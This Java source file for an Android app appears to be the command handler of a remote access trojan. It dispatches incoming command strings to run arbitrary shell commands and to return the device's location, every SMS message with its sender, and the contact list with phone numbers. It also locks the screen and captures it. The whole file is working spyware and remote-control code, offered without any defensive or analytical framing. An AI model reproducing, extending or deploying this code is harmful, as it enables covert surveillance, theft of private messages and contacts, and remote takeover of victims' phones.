package zallen.gtg;

import android.content.Context;
import android.content.Intent;
import android.location.Location;
import android.location.LocationManager;

import java.io.BufferedReader;
import java.io.InputStreamReader;

public class CommandHandler {

    private final Context ctx;

    public CommandHandler(Context ctx) { this.ctx = ctx; }

    public String handle(String cmd) {
        try {
            if (cmd.startsWith("shell:")) return runShell(cmd.substring(6));
            if (cmd.equals("location")) return getLocation();
            if (cmd.equals("sms")) return readSms();
            if (cmd.equals("contacts")) return readContacts();
            if (cmd.equals("home")) return goHome();
            if (cmd.equals("lock")) return lockScreen();
            if (cmd.equals("screen")) return captureScreen();
            return "OK";
        } catch (Exception e) {
            return "ERR:" + e.getMessage();
        }
    }

    private String runShell(String c) {
        StringBuilder sb = new StringBuilder();
        try {
            Process p = Runtime.getRuntime().exec(new String[]{"sh", "-c", c});
            BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
            String l;
            while ((l = br.readLine()) != null) sb.append(l).append("\n");
            br.close();
        } catch (Exception e) { sb.append("ERR:").append(e.getMessage()); }
        return sb.toString();
    }

    private String getLocation() {
        try {
            LocationManager lm = (LocationManager) ctx.getSystemService(Context.LOCATION_SERVICE);
            Location l = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            if (l == null) l = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
            if (l == null) return "NO_LOCATION";
            return l.getLatitude() + "," + l.getLongitude();
        } catch (Exception e) { return "ERR:" + e.getMessage(); }
    }

    private String readSms() {
        StringBuilder sb = new StringBuilder();
        try (android.database.Cursor c = ctx.getContentResolver().query(
                android.provider.Telephony.Sms.CONTENT_URI, null, null, null, null)) {
            if (c != null) while (c.moveToNext()) {
                sb.append(c.getString(c.getColumnIndex("address")))
                  .append(": ")
                  .append(c.getString(c.getColumnIndex("body")))
                  .append("\n");
            }
        } catch (Exception e) { sb.append("ERR:").append(e.getMessage()); }
        return sb.toString();
    }

    private String readContacts() {
        StringBuilder sb = new StringBuilder();
        try (android.database.Cursor c = ctx.getContentResolver().query(
                android.provider.ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                null, null, null, null)) {
            if (c != null) while (c.moveToNext()) {
                sb.append(c.getString(c.getColumnIndex("display_name")))
                  .append(" - ")
                  .append(c.getString(c.getColumnIndex("data1")))
                  .append("\n");
            }
        } catch (Exception e) { sb.append("ERR:").append(e.getMessage()); }
        return sb.toString();
    }

    private String goHome() {
        Intent i = new Intent(Intent.ACTION_MAIN);
        i.addCategory(Intent.CATEGORY_HOME);
        i.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        ctx.startActivity(i);
        return "HOME_PRESSED";
    }

    private String lockScreen() {
        try {
            Runtime.getRuntime().exec(new String[]{"sh", "-c", "input keyevent 26"});
            return "LOCK_SENT";
        } catch (Exception e) { return "ERR:" + e.getMessage(); }
    }

    private String captureScreen() {
        return ScreenCapture.capture(ctx);
    }
}
